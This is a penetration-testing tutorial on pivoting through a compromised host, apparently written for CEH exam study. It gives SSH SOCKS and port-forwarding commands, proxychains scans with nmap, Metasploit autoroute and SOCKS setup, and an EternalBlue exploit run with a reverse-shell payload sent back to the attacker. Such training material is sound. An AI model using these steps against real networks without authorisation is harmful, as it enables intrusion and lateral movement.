# Pivoting
## Understanding the network

- **Your laptop (attacker)**: `192.168.1.14`
- **Pivot machine**: has *two* network interfaces:
  - One on the same network as your laptop, e.g., `192.168.1.50` (this is how you initially reach it)
  - One on the internal network, e.g., `10.1.1.3` 
- **Internal target** (the machine you want to attack): let's say `10.1.1.100` (it could be any other machine in `10.1.1.0/24`)

So the pivot (`10.1.1.3`) is already inside the internal network, and you have compromised it (e.g., via SSH or an exploit). You will use it as a "jump box" to reach other internal machines like `10.1.1.100`.

---

## Method 1: SSH dynamic port forwarding (SOCKS proxy)

This works if the pivot machine runs SSH and you have valid credentials.

### Step 1: Create a SOCKS proxy through the pivot

From your laptop (`192.168.1.14`), connect to the pivot using its *external* IP (the one you can reach). Replace `user` and `192.168.1.50` with actual values.

```bash
ssh -D 1080 user@192.168.1.50 -N
```

- `-D 1080` sets up a SOCKS proxy on local port 1080.
- `-N` means no remote command, just forward.

If you have the pivot's internal IP `10.1.1.3` accessible directly (e.g., if you are already on the same network), you could use that too, but usually you reach it via the external IP.

### Step 2: Configure proxychains

Edit `/etc/proxychains4.conf` (or `/etc/proxychains.conf`). At the end, set:

```
[ProxyList]
socks4 127.0.0.1 1080
```

### Step 3: Scan internal machines through the proxy

Now any command prefixed with `proxychains` will route traffic through the pivot. For example, to scan the internal network:

```bash
proxychains nmap -sS -Pn -p 80,445,3389 10.1.1.100
```

Or to ping sweep (though ICMP may not work, use `-Pn`):

```bash
proxychains nmap -sS -Pn 10.1.1.0/24
```

### Step 4: Attack the internal target

Use proxychains with any tool. Example: use Metasploit's exploit (but Metasploit has its own pivot method – see below). For tools like `hydra`, `curl`, `sqlmap`, simply prefix with `proxychains`.

```bash
proxychains curl http://10.1.1.100
```

---

## Method 2: Pivoting with Metasploit (if you have a Meterpreter session)

This is the classic CEH pivoting technique.

### Step 1: Get a Meterpreter session on the pivot

Assume you already have a session (e.g., from an exploit or a payload). You can check with `sessions`.

### Step 2: Add a route to the internal network

In the Meterpreter session:

```bash
meterpreter > run autoroute -s 10.1.1.0/24
```

Verify:

```bash
meterpreter > run autoroute -p
```

### Step 3: Start a SOCKS proxy in Metasploit

Background the session (`Ctrl+Z`, then `y`). In the Metasploit console:

```bash
msf6 > use auxiliary/server/socks_proxy
msf6 > set SRVHOST 127.0.0.1
msf6 > set SRVPORT 1080
msf6 > set VERSION 4a
msf6 > run -j
```

Now you have a SOCKS proxy at `127.0.0.1:1080`.

### Step 4: Use proxychains as before

Same as method 1 – configure proxychains and scan/attack.

### Step 5: (Optional) Use Metasploit modules directly

Because you added the route, Metasploit modules can attack internal targets without proxychains. For example:

```bash
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 > set RHOSTS 10.1.1.100
msf6 > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST 192.168.1.14   # your laptop's IP
msf6 > run
```

Metasploit will route the exploit through the pivot automatically.

---

## Important clarifications

- **Your laptop IP (`192.168.1.14`)** is only used as the attacker's IP – it's where you receive reverse shells.
- The **pivot's internal IP (`10.1.1.3`)** is just one machine inside the internal network. It's not the final target; you use it to reach other internal machines (e.g., `10.1.1.100`).
- If you only know the pivot's internal IP but it's not directly reachable from your laptop, you must first compromise a machine that *is* reachable. That's the point of pivoting – you go through a compromised host to reach others.

If you have SSH access to the pivot, you can also use **port forwarding** to access a specific service on an internal machine without a full proxy. Example:

```bash
ssh -L 4444:10.1.1.100:3389 user@192.168.1.50 -N
```

Then `rdesktop 127.0.0.1:4444` would connect to the internal machine's RDP port.

---

## Summary of commands for your scenario

1. **SSH SOCKS proxy**:  
   `ssh -D 1080 user@<pivot_external_ip> -N`

2. **Proxychains scan**:  
   `proxychains nmap -sS -Pn -p 445 10.1.1.100`

3. **Metasploit route + socks**:  
   In Meterpreter: `run autoroute -s 10.1.1.0/24`  
   Then in msfconsole: `use auxiliary/server/socks_proxy; run -j`

Practice this in a lab (e.g., tryhackme.com "Wreath" or "Pivoting" rooms) to get comfortable. For the CEH exam, you'll likely need to set up a SOCKS proxy and then use `proxychains` to retrieve a flag from an internal machine.